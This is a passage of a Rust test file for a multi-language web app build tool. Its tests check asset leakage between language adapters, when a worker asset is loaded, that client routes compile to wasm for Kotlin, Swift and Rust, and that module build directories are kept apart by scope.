        "component App:\n  view:\n    text \"hi\"\n",
    )
    .unwrap();
    let plain_out = temp.path().join("out-plain");
    let plain_built = crate::build(&Build {
        app: plain_app,
        out: plain_out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(plain_built.verdict, Verdict::Pass, "{plain_built:?}");
    let leaked_swift = fs::read_dir(plain_out.join("assets"))
        .into_iter()
        .flatten()
        .flatten()
        .any(|e| e.file_name().to_string_lossy().contains("exact-swift"));
    assert!(
        !leaked_swift,
        "P9 violated: exact-swift adapter leaked into non-Swift web app"
    );
}

#[test]
fn only_blocking_libraries_without_direct_calls_load_a_worker() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path();
    fs::write(app.join("app.json"), "{}").unwrap();
    let names = ["greeting".to_owned()];
    for (suffix, worker) in [
        ("// blocking()", false),
        ("fn pause() { blocking(|| 7); }", true),
        (
            "fn pause() { blocking(|| 7); }\nfn twice(x: f64) -> f64 { x+x }",
            false,
        ),
    ] {
        let mut code = format!("{SIMPLE_APP_RS}\n{suffix}");
        if suffix.contains("twice") {
            code = code.replace("Simple: greeting", "Simple: greeting; twice");
        }
        fs::write(app.join("app.rs"), code).unwrap();
        let module = build_code_module(
            Some(app),
            &contract::compile(SIMPLE_CONTRACT).unwrap(),
            &names,
            &names,
            CompiledCode::Plain(vec![]),
            Turns::select(
                app,
                Language::Rust,
                !exact_library_build::direct::inspect(app, exact_library_build::Host::Web)
                    .unwrap()
                    .functions
                    .is_empty(),
            ),
            &parse_fetch_grants(&json!({})).unwrap(),
            false,
            "app",
            "app",
        )
        .unwrap();
        assert_eq!(
            module
                .assets
                .keys()
                .any(|p| p.starts_with("assets/exact-turn.")),
            worker,
            "{suffix}"
        );
    }
}

#[test]
fn client_routes_leave_compiled_answers_in_wasm() {
    use exact_library_build::{test_web_compiler, Language};
    let mut frozen = Vec::new();
    for (language, file, code) in [
        (
            Language::Kotlin,
            "app.kt",
            SIMPLE_APP_KT.replace(
                "hello from kotlin",
                "day ${kotlin.time.Clock.System.now().epochSeconds / 86400}",
            ),
        ),
        (
            Language::Swift,
            "app.swift",
            r#"import Foundation
import ExactApp
final class Greeting {
  func greeting() -> String { "year \(Calendar.current.component(.year, from: Date()))" }
}
let exactApp = exactExport(Greeting.self, "greeting")
"#
            .to_owned(),
        ),
        (Language::Rust, "app.rs", SIMPLE_APP_RS.to_owned()),
    ] {
        if !test_web_compiler(language) {
            continue;
        }
        let temp = tempfile::tempdir().unwrap();
        let app = temp.path().join("app");
        let out = temp.path().join("site");
        write_app(
            &app,
            SIMPLE_MANIFEST,
            r#"routes nav:
  home "/" render=client
component App:
  state seen = false
  resource greeting = greeting() as shape string
  action tap:
    seen = true
  view:
    column:
      text greeting
      button "Read" press=tap
      if seen:
        text "Read"
"#,
            None,
            None,
        );
        fs::write(app.join(file), code).unwrap();
        let built = crate::build(&Build {
            app,
            out: out.clone(),
            development: false,
            fragment: None,
        });
        assert_eq!(built.verdict, Verdict::Pass, "{file}: {built:?}");
        if !fs::read_dir(out.join("assets"))
            .into_iter()
            .flatten()
            .flatten()
            .any(|e| e.path().extension().is_some_and(|s| s == "wasm"))
        {
            frozen.push(file);
        }
    }
    assert!(
        frozen.is_empty(),
        "client sources frozen at build time: {frozen:?}"
    );
}

#[test]
fn module_build_directories_include_the_scope() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path();
    let mut paths = Vec::new();
    for scope in ["modules", "packages"] {
        let app = root.join(scope).join("deck");
        fs::create_dir_all(&app).unwrap();
        fs::write(
            app.join("module.contract"),
            "module:\n  read deal() -> string\n",
        )
        .unwrap();
        paths.push(library_dir(root, &app, Language::C));
    }
    assert_ne!(paths[0], paths[1]);
}
